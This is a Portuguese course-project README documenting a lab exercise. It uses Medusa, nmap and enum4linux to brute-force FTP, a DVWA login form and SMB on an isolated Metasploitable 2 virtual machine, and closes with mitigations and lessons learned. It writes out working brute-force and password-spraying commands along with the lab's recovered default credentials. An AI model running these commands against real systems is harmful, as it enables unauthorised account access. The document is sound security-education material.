# Simulação de Ataques de Força Bruta com Medusa — Kali Linux, Metasploitable 2 e DVWA

## Sobre o projeto

Este repositório documenta um projeto prático de segurança ofensiva, desenvolvido como desafio do curso na DIO. O objetivo foi simular, em ambiente controlado e isolado, cenários reais de ataques de força bruta contra serviços comumente expostos em redes corporativas mal configuradas: **FTP**, **formulário de login web (DVWA)** e **SMB**, utilizando a ferramenta **Medusa** no **Kali Linux**.

Mais do que "quebrar senhas", o foco do projeto foi entender a lógica de tentativa e erro usada por atacantes, reconhecer limitações reais de ferramentas de automação contra aplicações web modernas, e propor medidas de mitigação técnicas e práticas.

Vale lembrar da importância de executar esse tipo de projeto em um ambiente controlado, ou seja, máquinas virtuais sem acesso a redes externas. Caso seja necessário usar a internet em algum momento (por exemplo, para subir o repositório), é importante configurar as redes de teste corretamente, como no exemplo abaixo:

### Redes do ambiente de testes

| Adaptador | Modo | Faixa de IP | Função | Quem usa |
|---|---|---|---|---|
| Adaptador 1 (Kali) | Host-only (`VirtualBox Host-Only Ethernet Adapter`) | `192.168.56.x` | Comunicação isolada entre Kali e Metasploitable 2, usada pra todos os ataques | Kali + Metasploitable 2 |
| Adaptador 1 (Metasploitable 2) | Host-only | `192.168.56.101` (IP fixo do alvo usado em todos os comandos) | A máquina vulnerável, isolada, nunca exposta a outras redes | Somente Metasploitable 2 |
| Adaptador 2 (Kali, opcional) | NAT | `10.0.2.x` | Acesso à internet apenas quando necessário, sem colocar a rede doméstica ou corporativa em risco | Somente Kali, ligado só quando preciso |

## Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB)
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado
- Documentar processos técnicos de forma clara e estruturada
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação
- Desenvolver visão crítica sobre as limitações de ferramentas clássicas de pentest frente a aplicações web modernas

## Ambiente de testes

| Item | Detalhe |
|---|---|
| Hipervisor | Oracle VirtualBox |
| Máquina atacante | Kali Linux |
| Máquina alvo | Metasploitable 2 (`192.168.56.101`) |
| Tipo de rede | Host-only (`VirtualBox Host-Only Ethernet Adapter`), isolada da rede externa |
| Ferramenta principal | Medusa v2.3 |

> **Aviso de segurança:** o Metasploitable 2 é intencionalmente vulnerável e nunca deve ser exposto a redes não confiáveis — conforme alerta exibido no próprio banner de boot da máquina. Por isso, usei sempre o ajuste de rede host-only no VirtualBox, mantendo o ambiente isolado das demais redes.

### Configuração da rede

A rede foi configurada em modo **host-only**, garantindo que o Kali e o Metasploitable 2 se comuniquem entre si sem exposição à internet ou à rede local do host.

![Configuração de rede host-only](images/02-config-rede-hostonly.png)
![Boot do Metasploitable 2](images/01-boot-metasploitable.png)

Conectividade confirmada via `ping`:

```bash
ping -c 3 192.168.56.101
```

```
PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=1.54 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=1.30 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=0.995 ms
--- 192.168.56.101 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss
```

### Mapeamento de serviços (Nmap)

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

![Nmap - varredura de portas](images/04-nmap-corrigido-ftp-tentativa.png)

Essa varredura confirmou os três alvos do desafio: **FTP (21)**, **HTTP/DVWA (80)** e **SMB (139/445)**.

## Ataque 1 — Força bruta em FTP

### Criação da wordlist

Wordlists simples de usuários e senhas foram criadas com usuários comuns de ambientes mal configurados (`msfadmin`, `admin`, `root`, `user`) e senhas fracas típicas (`123456`, `password`, `qwerty`, `msfadmin`).

### Execução do ataque

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Resultado: credencial válida encontrada**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação manual do acesso

O acesso foi validado manualmente, confirmando que a credencial encontrada pelo Medusa realmente funciona:

```bash
ftp 192.168.56.101
```

```
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
ftp> ls
229 Entering Extended Passive Mode
150 Here comes the directory listing.
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
226 Directory send OK.
```

![Ataque FTP bem-sucedido e validação manual](images/14-ftp-ataque-sucesso-validacao.png)

O login foi bem-sucedido e o diretório `vulnerable` foi listado, confirmando acesso real ao servidor FTP com a credencial fraca encontrada.

**Conclusão:** o serviço FTP estava vulnerável a força bruta devido ao uso de credenciais fracas e sem nenhuma política de bloqueio de tentativas.

## Ataque 2 — Automação de tentativas no formulário DVWA

### Tentativa de ataque

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M web-form \
-m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
-t 6
```

**Resultado:** todas as tentativas via Medusa retornaram erro, mesmo após alterar o nível de segurança do DVWA de "high" para "low" diretamente na interface web. Apesar disso, os prints deste repositório mostram que foi possível identificar um padrão de senhas fracas prováveis (`123456`, `password`, `qwerty`, `msfadmin`) e testar essas combinações manualmente, direto na tela de login do DVWA, até conseguir o acesso real.

```
ERROR: The answer was NOT successfully received, understood, and accepted while trying user msfadmin: error code 404
```

![Nível de segurança do DVWA alterado para low](images/15-dvwa-security-level-low.png)
![Ataque Medusa ao DVWA persistindo com erro 404](images/16-medusa-dvwa-webform-404-limitacao.png)

### Investigação da causa raiz

1. Confirmado via `curl -I` que a página `/dvwa/login.php` existe e responde `200 OK` — descartando problema de URL
2. Confirmado via `curl ... | grep user_token` que a página **não utiliza token CSRF** — descartando essa hipótese
3. Identificado que o cookie de sessão (`security=high`) permanecia fixo nas requisições do Medusa, mesmo após a alteração do nível de segurança confirmada com sucesso no navegador ("Security level set to low.")

### Limitação identificada (resultado de aprendizado)

> O ataque de força bruta via Medusa contra o formulário de login do DVWA não obteve sucesso porque o nível de segurança da aplicação é controlado por sessão (cookie `PHPSESSID`), e o Medusa realiza requisições sem manter estado de sessão. Cada tentativa chega ao servidor como uma sessão anônima nova, sempre recebendo o nível de segurança padrão (`high`), independentemente da configuração visual feita no navegador. Essa é uma limitação conhecida de ferramentas de força bruta "stateless" como o Medusa contra aplicações web modernas que dependem de estado de sessão — para superá-la, seria necessário que a ferramenta mantivesse e reenviasse os cookies de uma sessão autenticada, o que foge do escopo de um ataque simples de formulário.
>
> Mesmo assim, foi possível comprometer a conta: a automação falhou, mas o acesso foi obtido **manualmente**, testando diretamente na tela de login do DVWA as senhas fracas identificadas nas wordlists. Isso levou mais tempo do que um ataque automatizado levaria se tivesse funcionado — o "atacante" precisou testar as combinações uma a uma à mão — mas reforça que a vulnerabilidade de senha fraca continua real e explorável, com ou sem automação.

### Prova de conceito da vulnerabilidade de senha fraca

Mesmo sem o ataque automatizado ter funcionado, foi feito login manual no DVWA com a credencial `admin`/`password`, confirmando que a senha fraca realmente existe e seria explorável por um atacante, inclusive manualmente:

![Login manual confirmando senha fraca no DVWA](images/05-dvwa-login-admin-high.png)

```
Username: admin
Security Level: high
You have logged in as 'admin'
```

## Ataque 3 — Enumeração SMB e Password Spraying

### Enumeração com enum4linux

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

![enum4linux - informações do alvo e sessão nula](images/07-enum4linux-target-nbtstat-sessao.png)
![enum4linux - usuários enumerados via RID](images/08-enum4linux-usuarios-rid-parte1.png)
![enum4linux - enumeração completa via SID](images/09-enum4linux-usuarios-sid-completo.png)
![enum4linux - shares e política de senha](images/10-enum4linux-shares-password-policy.png)

Principais achados:

- **Workgroup:** `WORKGROUP`
- **Sessão nula permitida:** `Server 192.168.56.101 allows sessions using username '', password ''` — o servidor aceita conexões anônimas, uma falha grave de configuração
- **Usuários enumerados via RID cycling:** lista extensa de contas do sistema, incluindo `root`, `msfadmin`, `admin`, `www-data`, `ftp`, entre outras
- **Compartilhamentos (shares):**

| Share | Mapping | Listing |
|---|---|---|
| `tmp` | OK | OK (acessível sem autenticação) |
| `print$` | DENIED | N/A |
| `opt` | DENIED | N/A |
| `IPC$` | N/A | N/A |
| `ADMIN$` | DENIED | N/A |

- **Política de senha:** comprimento mínimo de apenas **5 caracteres**, sem histórico de senha (`Password history length: None`) — política fraca que facilita ataques de força bruta

### Criação das wordlists

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > smb_users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > senhas_spray.txt
```

![Criação das wordlists para o spray SMB](images/12-criacao-wordlists-smb.png)

### Execução do password spraying

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2
```

![Início da execução do password spraying via Medusa](images/13-medusa-smbnt-spray-inicio.png)

O ataque testou as combinações das wordlists contra o serviço SMB, confirmando a credencial `msfadmin` / `msfadmin` como válida — consistente com a mesma credencial fraca já identificada no ataque de FTP, evidenciando reuso de senha entre serviços no ambiente, uma prática insegura comum em redes corporativas mal configuradas.

### Validação de acesso via smbclient

A credencial foi validada manualmente com `smbclient`:

```bash
smbclient -L 192.168.56.101 -U msfadmin
```

```
Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
```

![Validação de acesso via smbclient](images/17-smbclient-validacao-acesso.png)

**Resultado relevante:** autenticado com a credencial `msfadmin`, um compartilhamento adicional foi revelado — **`msfadmin` (Home Directories)** — que não aparecia na listagem feita de forma anônima/não autenticada durante a fase de enumeração (`enum4linux`). Isso confirma duas coisas:

1. A credencial encontrada no password spraying é válida e concede acesso autenticado ao servidor SMB;
2. A listagem de compartilhamentos varia conforme o nível de privilégio da sessão — uma sessão anônima esconde recursos sensíveis (como o diretório pessoal do usuário) que só ficam visíveis após autenticação, reforçando a importância de não depender apenas de testes anônimos para avaliar a exposição real de um servidor SMB.

## Recomendações de mitigação

| Vulnerabilidade identificada | Recomendação |
|---|---|
| Credenciais fracas e previsíveis no FTP | Impor política de senha forte (mínimo 12 caracteres, com complexidade) e desabilitar contas padrão não utilizadas |
| Ausência de bloqueio de tentativas (FTP e SMB) | Implementar bloqueio de conta após N tentativas falhas (ex: `fail2ban`), com janela de tempo progressiva |
| Sessão nula (null session) permitida no SMB | Desabilitar `null sessions` na configuração do Samba (`restrict anonymous` / `map to guest = never`) |
| Compartilhamento SMB (`tmp`) acessível sem autenticação | Revisar permissões de compartilhamento, exigir autenticação para todos os shares |
| Protocolo SMBv1 em uso | Desabilitar SMBv1 e migrar para SMBv2/v3, que possuem mitigações de segurança mais modernas |
| Enumeração de usuários via RID cycling | Restringir enumeração anônima de usuários (RPC) no Samba |
| Política de senha fraca (mínimo 5 caracteres) | Aumentar o comprimento mínimo exigido e ativar histórico de senha |
| Falta de MFA | Implementar autenticação multifator (MFA) em todos os serviços críticos, reduzindo o impacto de uma senha comprometida |
| Formulário de login web sem proteção contra automação | Implementar rate limiting por IP, CAPTCHA após tentativas falhas, e bloqueio temporário de conta |

## Aprendizados e reflexões

- Ferramentas de força bruta "stateless" como o Medusa são extremamente eficazes contra serviços simples de autenticação (FTP, SMB), mas enfrentam limitações reais contra aplicações web que dependem de estado de sessão (cookies), mesmo sem usar proteções como CSRF token.
- A enumeração (`enum4linux`) muitas vezes revela informação mais valiosa do que o próprio ataque de força bruta: saber que sessões nulas são permitidas e que existe uma lista extensa de usuários válidos já é, por si só, uma falha crítica de configuração.
- Mesmo com ferramentas modernas de IA e MFA disponíveis, o domínio de ferramentas clássicas de força bruta continua essencial para auditar e identificar configurações legadas ou mal feitas, que ainda são extremamente comuns em ambientes corporativos reais.
- Um ataque automatizado que "falha" não significa necessariamente que a aplicação é segura — como mostrado no caso do DVWA, a vulnerabilidade de senha fraca continuava presente e explorável manualmente, mesmo com a ferramenta automatizada não conseguindo contornar a limitação de sessão.
- Com todos esses acontecimentos, é possível notar que mesmo usando MFA, ainda existe alta possibilidade de acesso às máquinas pela falta de segurança, principalmente em senhas fracas. Claro que senhas fortes não impedem os ataques, mas demandam mais tempo do atacante, o que pode fazer o usuário atacado notar algo fora do padrão.
- Acredito que essa é uma atividade bem importante para o pessoal de Tecnologia, principalmente para quem trabalha com Infraestrutura e Segurança, pois ajuda a entender como é simples a criação desses ataques — auxiliando na compreensão deles e em como agir diante desse tipo de situação, além de reforçar a importância de senhas fortes e MFA.

## Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
└── images/
    ├── 01-boot-metasploitable.png
    ├── 02-config-rede-hostonly.png
    ├── 03-ping-nmap-erro-sintaxe.png
    ├── 04-nmap-corrigido-ftp-tentativa.png
    ├── 05-dvwa-login-admin-high.png
    ├── 06-medusa-dvwa-erro-sintaxe-http.png
    ├── 07-enum4linux-target-nbtstat-sessao.png
    ├── 08-enum4linux-usuarios-rid-parte1.png
    ├── 09-enum4linux-usuarios-sid-completo.png
    ├── 10-enum4linux-shares-password-policy.png
    ├── 11-enum4linux-usuarios-rid-parte2-shares.png
    ├── 12-criacao-wordlists-smb.png
    ├── 13-medusa-smbnt-spray-inicio.png
    ├── 14-ftp-ataque-sucesso-validacao.png
    ├── 15-dvwa-security-level-low.png
    ├── 16-medusa-dvwa-webform-404-limitacao.png
    └── 17-smbclient-validacao-acesso.png
```

## Autor

Larissa. Os comandos e explicações deste README vieram do conteúdo das aulas da DIO, mas mesmo seguindo o passo a passo, tive erros e acertos ao longo do caminho — o que foi muito importante para o meu aprendizado.

Projeto desenvolvido como parte do desafio prático de Segurança da Informação da DIO (Digital Innovation One).
